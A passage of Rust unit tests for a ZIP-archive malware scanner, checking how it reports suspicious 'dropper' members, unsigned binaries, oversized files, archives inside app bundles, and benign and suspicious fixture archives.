            .map(|i| Spec::deflated(&format!("s{i}.sh"), DROPPER))
            .collect();
        for i in 0..30 {
            let mut enc = Spec::stored(&format!("e{i}"), b"x");
            enc.flags = 1;
            enc.local_flags = 1;
            specs.push(enc);
        }
        let ctx = ctx(plain(&specs));
        let sig = member_signal(&ctx).unwrap();
        assert_eq!(sig.description.matches(".sh: ").count(), MAX_LISTED);
        assert!(
            sig.description.ends_with("; (+20 more)"),
            "{}",
            sig.description
        );
        let gaps = container_signal(&ctx).unwrap().description;
        assert!(gaps.contains("; (+27 more)"), "{gaps}");
    }

    #[test]
    fn an_unsigned_member_and_a_content_finding_are_two_categories() {
        let ctx = ctx(plain(&[
            Spec::stored("bin", &macho(None, None)),
            Spec::deflated("setup.sh", DROPPER),
        ]));
        let content = member_signal(&ctx).unwrap();
        assert!(
            !content.description.contains("bin:"),
            "{}",
            content.description
        );
        assert_eq!(content.category, SignalCategory::StaticSuspicion);
        assert_eq!(
            unsigned_signal(&ctx).unwrap().category,
            SignalCategory::ProvenanceConcern
        );
    }

    #[test]
    fn a_zip_past_the_read_limit_is_not_read() {
        let len = crate::context::MAX_CONTENT_BYTES as u64 + 4096;
        let path = crate::test_support::sparse_temp_file("zip-big", len);
        crate::test_support::write_at(&path, 0, b"PK\x03\x04");
        let ctx = ScanContext::load(&path);
        let _ = std::fs::remove_file(&path);
        assert!(ctx.truncated);
        assert!(member_signal(&ctx).is_none());
        assert!(ZipMemberRule.covers_truncation(&ctx));
        let sig = container_signal(&ctx).unwrap();
        assert!(
            sig.description.contains("over the read limit"),
            "{}",
            sig.description
        );
    }

    /// A ZIP inside an app bundle is read and scored like any other (#244).
    #[test]
    fn app_bundle_zip_read() {
        let dir = crate::test_support::write_temp_file("zip-app", b"");
        std::fs::remove_file(&dir).unwrap();
        let path = dir.join("X.app/Contents/Resources/r.zip");
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, plain(&[Spec::stored("setup.sh", DROPPER)])).unwrap();
        let ctx = ScanContext::load(&path);
        let read = inspection(&ctx).is_some();
        let signal = member_signal(&ctx);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(read);
        assert!(signal.is_some());
    }

    #[test]
    fn fixture_zips_scan_as_expected() {
        let fixture = |p: &str| {
            crate::scan::scan_file(&std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(p))
        };
        // Off macOS the quarantine-xattr rule can't run, so every file is Partial.
        let complete = if cfg!(target_os = "macos") {
            ScanCompleteness::Complete
        } else {
            ScanCompleteness::Partial
        };
        for p in [
            "fixtures/benign/document_ordinary.docx",
            "fixtures/benign/nested_archive_ordinary.zip",
            "fixtures/benign/ditto_streamed_ordinary.zip",
        ] {
            let r = fixture(p);
            assert_eq!(
                (r.completeness, r.signals.len()),
                (complete, 0),
                "{p}: {r:?}"
            );
        }
        for p in [
            "fixtures/suspicious/dropper_in_zip.zip",
            "fixtures/suspicious/dropper_in_nested_zip.zip",
        ] {
            let r = fixture(p);
            assert_eq!(r.completeness, complete, "{p}");
            assert_eq!(r.recommendation, Recommendation::Notify, "{p}");
            assert!(r.signals.iter().any(|s| s.id == "zip-member-suspicious"));
        }
        let r = fixture("fixtures/benign/unsigned_tools_ordinary.zip");
        assert_eq!(
            (r.completeness, r.recommendation),
            (complete, Recommendation::NoAction)
        );
        let ids: Vec<&str> = r.signals.iter().map(|s| s.id.as_str()).collect();
        assert_eq!(ids, ["zip-member-unsigned"]);
        let r = fixture("fixtures/suspicious/dropper_in_encrypted_zip.zip");
        assert_eq!(r.completeness, ScanCompleteness::Partial);
        assert_eq!(r.recommendation, Recommendation::NoAction);
        assert!(r.signals.iter().any(|s| s.id == "uninspected-container"));
    }
}
